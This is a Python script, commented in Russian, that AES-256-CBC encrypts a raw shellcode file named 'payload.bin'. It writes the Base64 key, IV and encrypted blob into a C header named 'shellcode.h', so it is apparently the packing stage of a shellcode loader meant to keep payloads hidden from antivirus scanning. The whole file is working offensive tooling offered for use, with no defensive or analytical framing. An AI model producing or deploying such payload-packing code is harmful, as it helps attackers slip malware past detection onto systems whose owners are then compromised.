import base64
import os
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend


def pad(data: bytes) -> bytes:
  """Дополняем данные по стандарту PKCS7 под размер блока AES (16 байт)"""
  block_size = 16
  padding_len = block_size - (len(data) % block_size)
  return data + bytes([padding_len] * padding_len)


def process_shellcode_header(bin_path: str, header_path: str):
  # 1. Проверяем наличие файлов
  if not os.path.exists(bin_path):
    print(f"[-] Ошибка: Бинарный файл '{bin_path}' не найден!")
    return

  if not os.path.exists(header_path):
    print(f"[-] Ошибка: Заголовочный файл '{header_path}' не найден!")
    return

  # 2. Читаем шеллкод
  with open(bin_path, "rb") as f:
    plaintext = f.read()

  print(f"[+] Загружен шеллкод: {len(plaintext)} байт")

  # 3. Генерируем криптографически стойкие AES-256 ключ (32 байта) и IV (16 байт)
  key = os.urandom(32)
  iv = os.urandom(16)

  # 4. Выполняем AES-CBC шифрование
  padded_data = pad(plaintext)
  cipher = Cipher(
      algorithms.AES(key), modes.CBC(iv), backend=default_backend()
  )
  encryptor = cipher.encryptor()
  ciphertext = encryptor.update(padded_data) + encryptor.finalize()

  # 5. Кодируем всё в Base64 (без лишних XOR-слоев)
  b64_key = base64.b64encode(key).decode("utf-8")
  b64_iv = base64.b64encode(iv).decode("utf-8")
  b64_blob = base64.b64encode(ciphertext).decode("utf-8")

  # 6. Читаем содержимое shellcode.h
  with open(header_path, "r", encoding="utf-8") as f:
    header_content = f.read()

  # 7. Заменяем плейсхолдеры на реальные значения
  new_content = header_content.replace("{{KEY}}", b64_key)
  new_content = new_content.replace("{{IV}}", b64_iv)
  new_content = new_content.replace("{{BLOB}}", b64_blob)

  # 8. Перезаписываем файл shellcode.h с новыми данными
  with open(header_path, "w", encoding="utf-8") as f:
    f.write(new_content)

  print(f"[+] Успешно! Файл '{header_path}' обновлен зашифрованными данными.")
  print(f"    - Ключ (Base64): {b64_key[:16]}...")
  print(f"    - IV (Base64):   {b64_iv}")
  print(f"    - Размер BLOB:   {len(b64_blob)} символов в Base64")


if __name__ == "__main__":
  # Укажите имена ваших файлов (при необходимости измените пути)
  BINARY_FILE = "payload.bin"
  HEADER_FILE = "shellcode.h"

  process_shellcode_header(BINARY_FILE, HEADER_FILE)
